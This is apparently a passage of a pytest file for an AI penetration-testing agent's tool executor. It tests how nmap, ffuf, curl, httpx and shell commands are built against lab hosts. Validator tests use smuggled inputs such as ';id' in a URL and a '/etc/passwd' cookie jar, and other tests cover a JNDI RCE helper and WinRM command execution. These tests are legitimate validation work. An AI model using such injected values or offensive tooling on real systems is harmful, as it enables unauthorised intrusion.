    monkeypatch.setattr(executor_module, "_httpx_tech_detect_model_missing", lambda: False)
    planted_wordlist = tmp_path / "common.txt"
    planted_wordlist.write_text("admin\nbackup\nconfig\n", encoding="utf-8")
    monkeypatch.setattr(
        executor_module,
        "_FFUF_COMMON_WORDLIST_CANDIDATES",
        (str(planted_wordlist),),
    )
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)

    cases = [
        (
            "gobuster_content_discovery",
            {"base_url": "http://192.168.78.130/"},
            ("gobuster", "dir", "-u", "http://192.168.78.130/"),
        ),
        (
            "feroxbuster_content_discovery",
            {"target": "http://192.168.78.130/"},
            ("feroxbuster", "-u", "http://192.168.78.130/"),
        ),
        (
            "ffuf_content_discovery",
            {"url": "http://192.168.78.130/admin"},
            ("ffuf", "-u", "http://192.168.78.130/admin/FUZZ"),
        ),
        (
            "httpx_probe",
            {"url": "http://192.168.78.130:8161", "probes": ["-title", "-tech-detect"]},
            ("pd-httpx", "-silent", "-json", "-no-color", "-td=true", "-timeout", "120", "-retries", "0", "-title"),
        ),
        (
            "nuclei_fingerprint",
            {"url": "http://192.168.78.130:8161", "severity_allowlist": "info,low"},
            ("nuclei", "-target", "http://192.168.78.130:8161"),
        ),
    ]

    for tool_id, arguments, expected_prefix in cases:
        tool = registry.get(tool_id)
        output = executor.execute(tool, PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, arguments)))
        assert output.status == "dry_run", output.stderr
        assert output.command[: len(expected_prefix)] == expected_prefix
        if tool_id in {"gobuster_content_discovery", "feroxbuster_content_discovery", "ffuf_content_discovery"}:
            if tool_id == "ffuf_content_discovery":
                assert str(planted_wordlist) in output.command
            else:
                assert "/usr/share/wordlists/dirb/common.txt" in output.command


def test_ffuf_inline_wordlist_is_materialized_to_temp_file(tmp_path: Path) -> None:
    """A model-provided inline list must not become a literal file path."""
    from agent.core.executor import _build_ffuf_content_discovery
    from agent.core.tool_registry import ToolRegistry

    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("ffuf_content_discovery")
    command = _build_ffuf_content_discovery(
        tool,
        {"url_template": "http://192.168.78.130/FUZZ", "wordlist": ["admin", "config", "backup"]},
    )
    assert command[0] == "ffuf"
    wordlist_path = command[command.index("-w") + 1]
    assert Path(wordlist_path).name.startswith("netsec-ffuf-wordlist-")
    assert "['" not in wordlist_path
    assert Path(wordlist_path).read_text(encoding="utf-8").splitlines() == ["admin", "config", "backup"]

    # comma-separated string also materialized
    command2 = _build_ffuf_content_discovery(
        tool,
        {"url_template": "http://192.168.78.130/FUZZ", "wordlist": "admin,config,backup"},
    )
    wordlist_path2 = command2[command2.index("-w") + 1]
    assert Path(wordlist_path2).name.startswith("netsec-ffuf-wordlist-")
    assert Path(wordlist_path2).read_text(encoding="utf-8").splitlines() == ["admin", "config", "backup"]

    # a real path stays a path
    planted_wordlist = tmp_path / "planted-wordlist.txt"
    planted_wordlist.write_text("admin\nbackup\n", encoding="utf-8")
    command3 = _build_ffuf_content_discovery(
        tool,
        {"url_template": "http://192.168.78.130/FUZZ", "wordlist": str(planted_wordlist)},
    )
    assert command3[command3.index("-w") + 1] == str(planted_wordlist)


def test_httpx_tech_detect_falls_back_offline_with_note(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import agent.core.executor as executor_module

    monkeypatch.setattr(executor_module, "_httpx_tech_detect_model_missing", lambda: True)
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)
    tool = registry.get("httpx_probe")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "urls_or_hosts": ["https://example.test"],
                    "tech_detect": True,
                    "timeout_seconds": 20,
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert "-td=false" in output.command
    assert "tech-detect skipped" in output.summary
    assert "model.json" in output.summary


def test_curl_http_probe_supports_cookie_replay(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)
    tool = registry.get("curl_http_probe")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "url": "https://example.test/",
                    "cookie": "session=abc123",
                    "cookie_jar": "artifacts/runs/run-a/challenge-cookies.json",
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert "-H" in output.command
    assert "Cookie: <redacted>" in output.command
    assert "-b" in output.command
    assert "artifacts/runs/run-a/challenge-cookies.json" in output.command

    blocked = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"url": "https://example.test/", "cookie_jar": "/etc/passwd"}),
        ),
    )
    assert blocked.status == "invalid_arguments"
    assert "cookie_jar" in blocked.summary


def test_curl_http_probe_supports_post_body_and_json(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)
    tool = registry.get("curl_http_probe")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "url": "https://example.test/login.php",
                    "method": "POST",
                    "body": "username=admin&password=secret&user_token=tok",
                    "body_type": "form",
                    "cookie": "PHPSESSID=abc",
                },
            ),
        ),
    )
    assert output.status == "dry_run"
    assert "-X" in output.command
    assert "POST" in output.command
    assert "--data" in output.command
    assert "--data" in output.command
    assert "<redacted>" in output.command
    assert "secret" not in output.command

    json_output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {"url": "https://example.test/api", "method": "POST", "body": '{"a":1}', "body_type": "json"},
            ),
        ),
    )
    assert json_output.status == "dry_run"
    assert "Content-Type: application/json" in json_output.command
    assert "--data" in json_output.command


def test_curl_http_probe_supports_session_aware_multipart_upload() -> None:
    from agent.core.executor import _build_curl_http_probe

    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("curl_http_probe")
    plan = _build_curl_http_probe(
        tool,
        {
            "url": "https://example.test/upload",
            "method": "POST",
            "cookie": "session=abc",
            "multipart_fields": {"MAX_FILE_SIZE": "1000", "Upload": "Upload"},
            "multipart_file": {
                "name": "uploaded",
                "filename": "marker.txt",
                "content_type": "text/plain",
                "content": "NETSEC_UPLOAD_MARKER",
            },
        },
    )

    assert "--form-string" in plan.argv
    assert "MAX_FILE_SIZE=1000" in plan.argv
    assert "uploaded=@-;filename=marker.txt;type=text/plain" in plan.argv
    assert plan.stdin == "NETSEC_UPLOAD_MARKER"
    assert "NETSEC_UPLOAD_MARKER" not in plan.display_argv

    with pytest.raises(ToolExecutionError):
        _build_curl_http_probe(
            tool,
            {
                "url": "https://example.test/upload",
                "method": "POST",
                "body": "uploaded=marker",
                "multipart_fields": {"Upload": "Upload"},
            },
        )


def test_curl_http_probe_accepts_an_explicit_cookie_session_without_username() -> None:
    from agent.core.executor import _build_curl_http_probe

    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("curl_http_probe")
    plan = _build_curl_http_probe(
        tool,
        {
            "url": "https://example.test/private",
            "auth_mode": "configured_credential",
            "cookie": "PHPSESSID=already-authenticated",
        },
    )

    assert "Cookie: PHPSESSID=already-authenticated" in plan.argv
    assert "--user" not in plan.argv


def test_httpx_probe_supports_cookie_header(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from agent.core import executor as executor_module

    monkeypatch.setattr(executor_module, "_httpx_tech_detect_model_missing", lambda: False)
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)
    tool = registry.get("httpx_probe")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "urls_or_hosts": ["https://example.test"],
                    "cookie": "iP188UAHhEoDO=abc",
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert "-H" in output.command
    assert "Cookie: iP188UAHhEoDO=abc" in output.command


def test_httpx_probe_normalizes_headers_and_drops_invalid_headers_flag(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from agent.core import executor as executor_module

    monkeypatch.setattr(executor_module, "_httpx_tech_detect_model_missing", lambda: False)
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)
    tool = registry.get("httpx_probe")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "urls_or_hosts": ["https://example.test"],
                    "headers": {"X-Test": "abc", "X-Another": "def"},
                    "probes": "-title -headers 'X-Foo: bar' -status-code",
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert "-H" in output.command
    assert "X-Test: abc" in output.command
    assert "X-Another: def" in output.command
    # The invalid -headers flag and its value are removed from probe flags.
    assert "-headers" not in output.command
    assert "-title" in output.command
    assert "-status-code" in output.command


def test_browser_challenge_solve_builds_challenge_command(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)
    tool = registry.get("browser_challenge_solve")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "url": "https://example.test/",
                    "max_wait_seconds": 20,
                    "cookie_jar_path": "artifacts/runs/run-a/challenge-cookies.json",
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert "--mode" in output.command
    assert "challenge" in output.command
    assert "--challenge-wait" in output.command
    assert "20" in output.command
    assert "--cookie-jar" in output.command


def test_command_template_blocks_unsafe_paths_and_values(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)
    tool = registry.get("feroxbuster_content_discovery")

    outside = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"url": "http://192.168.78.130/", "wordlist": "C:/Windows/System32/drivers/etc/hosts"}),
        ),
    )
    unsafe_value = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"url": "http://192.168.78.130/;id", "wordlist": "/usr/share/wordlists/dirb/common.txt"}),
        ),
    )

    assert outside.status == "invalid_arguments"
    assert "outside approved roots" in outside.stderr
    assert unsafe_value.status == "invalid_arguments"
    assert "Unsafe template value" in unsafe_value.stderr


def test_tool_inventory_and_runtime_registration_tools(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)

    inventory_tool = registry.get("tool_inventory_query")
    inventory_output = executor.execute(
        inventory_tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(inventory_tool.id, {"include_templates": True})),
    )
    proposal_tool = registry.get("tool_registration_propose")
    proposal_output = executor.execute(
        proposal_tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(proposal_tool.id, {"binary": "feroxbuster"})),
    )

    assert inventory_output.status == "success"
    assert inventory_output.parsed_findings[0]["type"] == "tool_inventory_result"
    assert "registration_templates" in inventory_output.stdout
    assert proposal_output.status == "success"
    assert proposal_output.parsed_findings[0]["type"] == "tool_registration_proposal"
    assert proposal_output.parsed_findings[0]["tool_id"] == "feroxbuster_content_discovery"


def test_tool_inventory_exposes_jndi_helper_capabilities(monkeypatch: pytest.MonkeyPatch) -> None:
    def fake_which(binary: str) -> str | None:
        if binary in {"java", "javac", "mvn"}:
            return f"/usr/bin/{binary}"
        return None

    def fake_glob(pattern: str, *, max_matches: int = 8) -> list[Path]:
        if "marshalsec" in pattern:
            return [Path("/tmp/marshalsec/target/marshalsec-test-all.jar")]
        return []

    monkeypatch.setattr(tool_discovery.shutil, "which", fake_which)
    monkeypatch.setattr(tool_discovery, "_glob_existing_paths", fake_glob)
    tool_discovery.clear_tool_discovery_cache()

    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    inventory = tool_discovery.discover_known_tools(registry)
    compact = tool_discovery.compact_tool_inventory(registry)

    rows = {row["binary"]: row for row in inventory["tools"]}
    assert rows["marshalsec"]["available"] is True
    assert rows["marshalsec"]["path"].endswith("marshalsec-test-all.jar")
    helpers = compact["available_specialized_helpers"]
    assert any(item["binary"] == "marshalsec" and item["category"] == "jndi_rce_helper" for item in helpers)
    assert all(item["binary"] != "java" for item in helpers)


def test_nmap_scan_builds_capability_profiles(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("nmap_scan")

    host_discovery = executor.execute(
        tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, {"scan_profile": "host_discovery", "target": "192.168.78.130"})),
    )
    timed_host_discovery = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"scan_profile": "host_discovery", "target": "192.168.78.130", "timing": "T3"}),
        ),
    )
    slow_host_discovery = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "scan_profile": "host_discovery",
                    "target": "192.168.78.130",
                    "timing": "T3",
                    "max_retries": 2,
                    "host_timeout": "45s",
                },
            ),
        ),
    )
    targeted = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "scan_profile": "targeted_scripts",
                    "target": "192.168.78.130",
                    "ports": ["61616"],
                    "scripts": ["banner"],
                    "timing": "T3",
                },
            ),
        ),
    )

    assert host_discovery.command == (
        "nmap",
        "-n",
        "-sn",
        "-T4",
        "--max-retries",
        "1",
        "--host-timeout",
        "15s",
        "192.168.78.130",
    )
    assert timed_host_discovery.command == (
        "nmap",
        "-n",
        "-sn",
        "-T3",
        "--max-retries",
        "1",
        "--host-timeout",
        "15s",
        "192.168.78.130",
    )
    assert slow_host_discovery.command == (
        "nmap",
        "-n",
        "-sn",
        "-T3",
        "--max-retries",
        "2",
        "--host-timeout",
        "45s",
        "192.168.78.130",
    )
    assert "--script" in targeted.command
    assert "banner" in targeted.command
    assert "-T3" in targeted.command


def test_nmap_host_discovery_timeout_keeps_partial_text_findings(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("nmap_host_discovery")

    def fake_run(*args: Any, **kwargs: Any) -> Any:
        exc = subprocess.TimeoutExpired(cmd=args[0], timeout=kwargs.get("timeout"))
        exc.stdout = (
            b"Starting Nmap 7.98\n"
            b"Nmap scan report for 10.134.87.142\n"
            b"Host is up (0.00041s latency).\n"
        )
        exc.stderr = b""
        raise exc

    monkeypatch.setattr("agent.core.executor.shutil.which", lambda _binary: "/usr/bin/nmap")
    monkeypatch.setattr("agent.core.executor.subprocess.run", fake_run)

    output = executor.execute(
        tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, {"target": "10.134.87.0/24"})),
    )

    assert output.status == "timeout"
    assert "Nmap scan report for 10.134.87.142" in output.stdout
    assert any(
        item.get("type") == "target_candidate" and item.get("host") == "10.134.87.142"
        for item in output.parsed_findings
    )


def test_nmap_scan_extra_args_allow_deep_version_fingerprinting(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("nmap_scan")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "scan_profile": "service_version",
                    "target": "192.168.78.130",
                    "ports": ["8080"],
                    "extra_args": ["--version-all", "--version-intensity 9", "-Pn", "-n"],
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert "--version-all" in output.command
    assert "--version-intensity" in output.command
    assert "9" in output.command
    assert "-Pn" in output.command
    assert "-n" in output.command


def test_nmap_scan_extra_args_are_passed_through_without_adapter_allowlist(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("nmap_scan")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "scan_profile": "service_version",
                    "target": "192.168.78.130",
                    "ports": ["8080"],
                    "extra_args": ["--script vuln", "-oN out.txt"],
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert "--script" in output.command
    assert "vuln" in output.command
    assert "-oN" in output.command
    assert "out.txt" in output.command


def test_nmap_scan_rejects_deprecated_extra_safe_args_alias() -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    schema = next(
        item["function"]["parameters"]
        for item in registry.to_deepseek_tools()
        if item["function"]["name"] == "nmap_scan"
    )

    assert "extra_safe_args" not in schema["properties"]
    assert schema["additionalProperties"] is False


def test_nmap_scan_accepts_common_model_aliases_and_safe_script_wildcard(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("nmap_scan")

    full = executor.execute(
        tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, {"scan_profile": "all_ports", "target": "192.168.78.130"})),
    )
    targeted = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "scan_profile": "vuln",
                    "target": "192.168.78.130",
                    "ports": ["445"],
                    "scripts": ["smb-vuln*"],
                },
            ),
        ),
    )

    assert full.status == "dry_run"
    assert full.command[full.command.index("-p") + 1] == "-"
    assert targeted.status == "dry_run"
    scripts = targeted.command[targeted.command.index("--script") + 1]
    assert "smb-vuln-ms17-010" in scripts


def test_nmap_scan_defaults_to_full_tcp_when_profile_omitted(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("nmap_scan")

    output = executor.execute(
        tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, {"target": "192.168.78.130"})),
    )

    assert output.status == "dry_run"
    assert output.request_arguments["scan_profile"] == "full_tcp"
    assert output.command[output.command.index("-p") + 1] == "-"
    assert "--open" in output.command
    assert "-sV" in output.command


def test_local_file_tools_execute_inside_project_roots(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False)

    read_tool = registry.get("local_file_read")
    read_output = executor.execute(
        read_tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(read_tool.id, {"path": "configs/shared/tool-registry.yaml", "max_chars": 80})),
    )
    list_tool = registry.get("local_file_list")
    list_output = executor.execute(
        list_tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(list_tool.id, {"path": "configs", "max_entries": 5})),
    )
    write_tool = registry.get("local_file_write_artifact")
    write_output = executor.execute(
        write_tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(write_tool.id, {"path": "notes/test.txt", "content": "hello"})),
    )

    assert read_output.status == "success"
    assert "version" in read_output.stdout
    assert list_output.status == "success"
    assert list_output.parsed_findings[0]["type"] == "local_file_list"
    assert write_output.status == "success"
    assert "local_file_write" in write_output.stdout
    assert '"serve_hints"' in write_output.stdout
    assert '"preferred_server_cwd": "artifacts"' in write_output.stdout
    assert '"if_serving_artifacts_dir_url_path": "/notes/test.txt"' in write_output.stdout


def test_local_file_read_allows_configured_tool_source_roots(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    tool_root = tmp_path / "tool-source"
    module_path = tool_root / "modules" / "exploit.rb"
    module_path.parent.mkdir(parents=True)
    module_path.write_text("class Exploit\nend\n", encoding="utf-8")
    monkeypatch.setenv("NETSEC_LOCAL_READ_ROOTS", str(tool_root))

    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=False)
    tool = registry.get("local_file_read")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"path": str(module_path), "max_chars": 80}),
        ),
    )

    assert output.status == "success"
    assert "class Exploit" in output.stdout


def test_local_file_write_artifact_normalizes_existing_run_artifact_path(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=False)
    write_tool = registry.get("local_file_write_artifact")
    model_seen_path = Path("artifacts") / "runs" / store.run_id / "artifacts" / "proofs" / "l4.py"

    output = executor.execute(
        write_tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(write_tool.id, {"path": str(model_seen_path), "content": "print('proof')"}),
        ),
    )

    expected = store.run_dir / "artifacts" / "proofs" / "l4.py"
    assert output.status == "success"
    assert expected.exists()
    assert not (store.run_dir / "artifacts" / model_seen_path).exists()


def test_local_file_write_artifact_maps_artifacts_prefix_to_current_run(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=False)
    write_tool = registry.get("local_file_write_artifact")
    global_artifact = Path.cwd() / "artifacts" / "unit-parent-artifact-should-not-exist.py"
    if global_artifact.exists():
        global_artifact.unlink()

    output = executor.execute(
        write_tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                write_tool.id,
                {"path": "artifacts/unit-parent-artifact-should-not-exist.py", "content": "print('scoped')"},
            ),
        ),
    )

    expected = store.run_dir / "artifacts" / "unit-parent-artifact-should-not-exist.py"
    assert output.status == "success"
    assert expected.exists()
    assert not global_artifact.exists()
    assert '"artifact_relative_path": "unit-parent-artifact-should-not-exist.py"' in output.stdout


def test_local_file_write_artifact_maps_absolute_project_artifact_to_current_run(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=False)
    write_tool = registry.get("local_file_write_artifact")
    global_artifact = Path.cwd() / "artifacts" / "unit-absolute-parent-artifact-should-not-exist.py"
    if global_artifact.exists():
        global_artifact.unlink()

    output = executor.execute(
        write_tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(write_tool.id, {"path": str(global_artifact), "content": "print('scoped')"}),
        ),
    )

    expected = store.run_dir / "artifacts" / "unit-absolute-parent-artifact-should-not-exist.py"
    assert output.status == "success"
    assert expected.exists()
    assert not global_artifact.exists()
    assert '"artifact_relative_path": "unit-absolute-parent-artifact-should-not-exist.py"' in output.stdout


def test_local_file_write_artifact_strips_nested_run_prefix_under_artifact_root(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=False)
    write_tool = registry.get("local_file_write_artifact")
    nested = store.run_dir / "artifacts" / "runs" / store.run_id / "SUMMARY.txt"

    output = executor.execute(
        write_tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(write_tool.id, {"path": str(nested), "content": "summary"}),
        ),
    )

    expected = store.run_dir / "artifacts" / "SUMMARY.txt"
    assert output.status == "success"
    assert expected.exists()
    assert '"artifact_relative_path": "SUMMARY.txt"' in output.stdout
    assert not nested.exists()


def test_local_file_write_artifact_reports_run_root_url_path(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=False)
    write_tool = registry.get("local_file_write_artifact")

    output = executor.execute(
        write_tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(write_tool.id, {"path": "exploit.xml", "content": "<beans/>"}),
        ),
    )

    assert output.status == "success"
    assert '"run_relative_path": "artifacts/exploit.xml"' in output.stdout
    assert '"if_serving_run_root_url_path": "/artifacts/exploit.xml"' in output.stdout
    assert '"if_serving_artifacts_dir_url_path": "/exploit.xml"' in output.stdout


def test_local_shell_command_allows_kali_shell_and_redacts(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("local_shell_command")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "command": "python3 -m pip install pywinrm && netexec winrm 192.168.78.130 -u Administrator -p secret -x whoami",
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert output.command[:2] == ("sh", "-lc")
    assert "python3 -m pip install pywinrm" in output.command[2]
    assert "secret" not in output.command[2]
    assert "<redacted>" in output.command[2]
    assert "secret" not in output.request_arguments["command"]


def test_executor_uses_noninteractive_stdin_defaults_for_local_commands(tmp_path: Path, monkeypatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("local_shell_command")
    call = ToolCall(tool_id=tool.id, arguments={"command": "printf probe"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)

    recorded: dict[str, Any] = {}

    def fake_run(*args: Any, **kwargs: Any) -> Any:
        recorded["stdin"] = kwargs.get("stdin")
        recorded["input"] = kwargs.get("input")
        recorded["start_new_session"] = kwargs.get("start_new_session")

        class Result:
            returncode = 0
            stdout = "probe\n"
            stderr = ""

        return Result()

    monkeypatch.setattr("agent.core.executor.subprocess.run", fake_run)

    output = executor.execute(tool, decision)

    assert output.status == "success"
    assert recorded["stdin"] is subprocess.DEVNULL
    assert recorded["input"] is None
    assert recorded["start_new_session"] is True


def test_executor_uses_input_without_stdin_when_local_command_has_stdin(tmp_path: Path, monkeypatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("local_shell_command")
    call = ToolCall(tool_id=tool.id, arguments={"command": "cat", "stdin": "probe\n"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)

    recorded: dict[str, Any] = {}

    def fake_run(*args: Any, **kwargs: Any) -> Any:
        recorded["stdin_present"] = "stdin" in kwargs
        recorded["stdin"] = kwargs.get("stdin")
        recorded["input"] = kwargs.get("input")

        class Result:
            returncode = 0
            stdout = "probe\n"
            stderr = ""

        return Result()

    monkeypatch.setattr("agent.core.executor.subprocess.run", fake_run)

    output = executor.execute(tool, decision)

    assert output.status == "success"
    assert recorded["stdin_present"] is False
    assert recorded["stdin"] is None
    assert recorded["input"] == "probe\n"
    assert "<stdin>" in output.command


def test_executor_uses_input_without_stdin_for_external_tool_stdin(tmp_path: Path, monkeypatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("httpx_probe")
    call = ToolCall(tool_id=tool.id, arguments={"urls_or_hosts": ["http://192.168.78.130:8161"], "probes": "-title"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)

    recorded: dict[str, Any] = {}

    monkeypatch.setattr("agent.core.executor.shutil.which", lambda _binary: "/usr/bin/pd-httpx")

    def fake_run(*args: Any, **kwargs: Any) -> Any:
        recorded["args"] = args
        recorded["stdin_present"] = "stdin" in kwargs
        recorded["stdin"] = kwargs.get("stdin")
        recorded["input"] = kwargs.get("input")

        class Result:
            returncode = 0
            stdout = '{"url":"http://192.168.78.130:8161","status_code":200}\n'
            stderr = ""

        return Result()

    monkeypatch.setattr("agent.core.executor.subprocess.run", fake_run)

    output = executor.execute(tool, decision)

    assert output.status == "success"
    assert recorded["stdin_present"] is False
    assert recorded["stdin"] is None
    assert "http://192.168.78.130:8161" in recorded["input"]


def test_target_shell_command_uses_requested_bounded_timeout(tmp_path: Path, monkeypatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("target_shell_command")
    call = ToolCall(
        tool_id=tool.id,
        arguments={"target": "192.168.78.130", "command": "echo PWNED && sleep 10", "timeout_seconds": 7},
    )
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)

    recorded: dict[str, Any] = {}

    def fake_run(*args: Any, **kwargs: Any) -> Any:
        recorded["args"] = args
        recorded["timeout"] = kwargs.get("timeout")
        recorded["stdin"] = kwargs.get("stdin")
        recorded["input"] = kwargs.get("input")

        class Result:
            returncode = 0
